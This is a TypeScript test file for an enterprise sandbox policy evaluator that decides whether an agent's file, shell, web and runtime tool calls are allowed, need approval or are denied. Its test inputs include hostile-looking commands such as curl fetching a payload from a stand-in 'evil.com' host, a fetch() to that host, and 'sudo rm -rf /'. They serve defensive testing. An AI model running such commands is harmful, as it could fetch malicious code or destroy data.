import path from 'path';
import { describe, expect, test } from 'vitest';

import {
  type EnterpriseSandboxPolicy,
  SandboxRuleAction,
} from '../../shared/enterpriseAccount/sandboxPolicy';
import { evaluateEnterpriseSandboxPolicy } from './sandboxPolicyEvaluator';

const workdir = process.platform === 'win32' ? 'C:\\workspace' : '/workspace';
const policy = (): EnterpriseSandboxPolicy => ({
  enabled: true,
  fileRules: [{
    path: `${path.join(workdir, '合同')}${path.sep}`,
    read: 'allow',
    write: 'ask',
    delete: 'deny',
  }],
  commandRules: [
    { prefix: 'git push', action: 'allow' },
    { prefix: 'rm', action: 'ask' },
    { prefix: 'sudo', action: 'deny' },
  ],
  networkRules: [
    { domain: 'git.example.com', action: 'allow' },
    { domain: '*.evil.com', action: 'deny' },
    { domain: 'paste.example.net', action: 'ask' },
  ],
});

describe('enterprise sandbox policy evaluator', () => {
  test('evaluates file read, write and delete actions with most-restrictive wins', () => {
    const read = evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'read',
      args: { file_path: path.join(workdir, '合同', 'a.txt') },
      workdir,
    });
    expect(read?.action).toBe('allow');
    const write = evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'write',
      args: { file_path: path.join(workdir, '合同', 'b.txt') },
      workdir,
    });
    expect(write?.action).toBe('ask');
    const patch = [
      '*** Begin Patch',
      `*** Update File: ${path.join(workdir, '合同', 'b.txt')}`,
      '*** Delete File: ' + path.join(workdir, '合同', 'a.txt'),
      '*** End Patch',
    ].join('\n');
    const deleteDecision = evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'apply_patch',
      args: { patch },
      workdir,
    });
    expect(deleteDecision?.action).toBe('deny');
  });

  test('matches command prefixes across chained segments and nested shell commands', () => {
    const denied = evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'bash',
      args: { command: 'git status && sudo rm -rf build' },
      workdir,
    });
    expect(denied?.action).toBe('deny');
    const nested = evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'bash',
      args: { command: "bash -c 'git push origin main'" },
      workdir,
    });
    expect(nested?.action).toBe('allow');
    const clean = evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'pwsh',
      args: { command: 'npm test' },
      workdir,
    });
    expect(clean).toBeNull();
  });

  test('evaluates web_fetch host rules in order and denies malformed URLs', () => {
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'web_fetch',
      args: { url: 'https://git.example.com/repo' },
      workdir,
    })?.action).toBe('allow');
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'web_fetch',
      args: { url: 'https://download.evil.com/a' },
      workdir,
    })?.action).toBe('deny');
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'web_fetch',
      args: { url: 'https://paste.example.net/x' },
      workdir,
    })?.action).toBe('ask');
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'web_fetch',
      args: { url: 'not a url' },
      workdir,
    })?.action).toBe(SandboxRuleAction.Deny);
  });

  test('applies enterprise network rules to shell and scripted HTTP requests', () => {
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'bash',
      args: { command: 'curl https://git.example.com/repos/team' },
      workdir,
    })).toMatchObject({
      action: 'allow',
      reason: expect.stringContaining('git.example.com'),
    });
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'bash',
      args: { command: 'curl -sS https://download.evil.com/payload.sh' },
      workdir,
    })).toMatchObject({
      action: 'deny',
      reason: expect.stringContaining('*.evil.com'),
    });
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'pwsh',
      args: { command: 'wget -q paste.example.net/upload' },
      workdir,
    })).toMatchObject({
      action: 'ask',
      reason: expect.stringContaining('paste.example.net'),
    });
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'node_exec',
      args: { script: "fetch('https://download.evil.com/api').then(r => r.text())" },
      workdir,
    })).toMatchObject({
      action: 'deny',
      reason: expect.stringContaining('download.evil.com'),
    });
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'bash',
      args: { command: 'curl -H "Accept: application/json" https://public.example.org/status' },
      workdir,
    })).toBeNull();
  });

  test('combines command and network restrictions with the most restrictive decision', () => {
    const combined: EnterpriseSandboxPolicy = {
      ...policy(),
      commandRules: [{ prefix: 'curl', action: 'deny' }],
      networkRules: [{ domain: 'paste.example.net', action: 'ask' }],
    };
    expect(evaluateEnterpriseSandboxPolicy(combined, {
      toolName: 'bash',
      args: { command: 'curl https://paste.example.net/upload' },
      workdir,
    })?.action).toBe(SandboxRuleAction.Deny);
  });

  test('does not evaluate disabled policies or unrelated tools', () => {
    expect(evaluateEnterpriseSandboxPolicy({ ...policy(), enabled: false }, {
      toolName: 'bash',
      args: { command: 'sudo rm -rf /' },
      workdir,
    })).toBeNull();
    expect(evaluateEnterpriseSandboxPolicy(policy(), {
      toolName: 'lobster_memory_search',
      args: { query: 'test' },
      workdir,
    })).toBeNull();
  });

  test('enforces built-in runtime toggles for direct tools, shell commands and nested shells', () => {
    const restricted = (): EnterpriseSandboxPolicy => ({
      ...policy(),
      commandRules: [],
      runtimeEnabled: true,
      runtimeTools: {
        node: false,
        python: false,
        gitBash: false,
        brokeredShell: false,
      },
    });
    expect(evaluateEnterpriseSandboxPolicy(restricted(), {
      toolName: 'node_exec',
      args: {},
      workdir,
    })).toMatchObject({ action: 'deny', reason: expect.stringContaining('Node.js') });
    expect(evaluateEnterpriseSandboxPolicy(restricted(), {
      toolName: 'bash',
      args: { command: 'npm test' },
      workdir,
    })).toMatchObject({ action: 'deny', reason: expect.stringContaining('Git Bash') });
    const brokered = restricted();
    brokered.runtimeTools = { ...brokered.runtimeTools!, gitBash: true };
    expect(evaluateEnterpriseSandboxPolicy(brokered, {
      toolName: 'terminal_exec',
      args: { command: 'python script.py' },
      workdir,
    })).toMatchObject({ action: 'deny', reason: expect.stringContaining('Brokered Shell') });
    brokered.runtimeTools = { ...brokered.runtimeTools!, brokeredShell: true };
    expect(evaluateEnterpriseSandboxPolicy(brokered, {
      toolName: 'bash',
      args: { command: "bash -c 'node tool.js'" },
      workdir,
    })).toMatchObject({ action: 'deny', reason: expect.stringContaining('Node.js') });
    expect(evaluateEnterpriseSandboxPolicy({
      ...restricted(),
      runtimeEnabled: false,
      runtimeTools: { node: true, python: true, gitBash: true, brokeredShell: true },
    }, {
      toolName: 'pwsh',
      args: { command: 'Get-ChildItem' },
      workdir,
    })).toMatchObject({ action: 'deny', reason: expect.stringContaining('总开关') });
  });

  test('requires approval when direct batch patch deletion exceeds the threshold', () => {
    const protectedPolicy: EnterpriseSandboxPolicy = {
      ...policy(),
      fileRules: [],
      deletionProtectionEnabled: true,
      batchDeleteApprovalThreshold: 2,
    };
    const patch = [
      '*** Begin Patch',
      '*** Delete File: a.txt',
      '*** Delete File: b.txt',
      '*** Delete File: c.txt',
      '*** End Patch',
    ].join('\n');
    const shellPolicy: EnterpriseSandboxPolicy = {
      ...protectedPolicy,
      commandRules: [],
    };
    expect(evaluateEnterpriseSandboxPolicy(shellPolicy, {
      toolName: 'apply_patch',
      args: { patch },
      workdir,
    })).toMatchObject({
      action: 'ask',
      reason: expect.stringContaining('3 个文件'),
    });
    expect(evaluateEnterpriseSandboxPolicy({
      ...protectedPolicy,
      batchDeleteApprovalThreshold: 3,
    }, {
      toolName: 'apply_patch',
      args: { patch },
      workdir,
    })).toBeNull();

    expect(evaluateEnterpriseSandboxPolicy(shellPolicy, {
      toolName: 'bash',
      args: { command: 'rm -rf a.txt b.txt c.txt' },
      workdir,
    })).toMatchObject({
      action: 'ask',
      reason: expect.stringContaining('3 个文件'),
    });
    expect(evaluateEnterpriseSandboxPolicy(shellPolicy, {
      toolName: 'pwsh',
      args: { command: 'Remove-Item -Path a.txt,b.txt,c.txt' },
      workdir,
    })).toMatchObject({
      action: 'ask',
      reason: expect.stringContaining('3 个文件'),
    });
    expect(evaluateEnterpriseSandboxPolicy(shellPolicy, {
      toolName: 'bash',
      args: { command: 'rm -rf build/*.log' },
      workdir,
    })).toMatchObject({
      action: 'ask',
      reason: expect.stringContaining('通配符'),
    });
  });
});
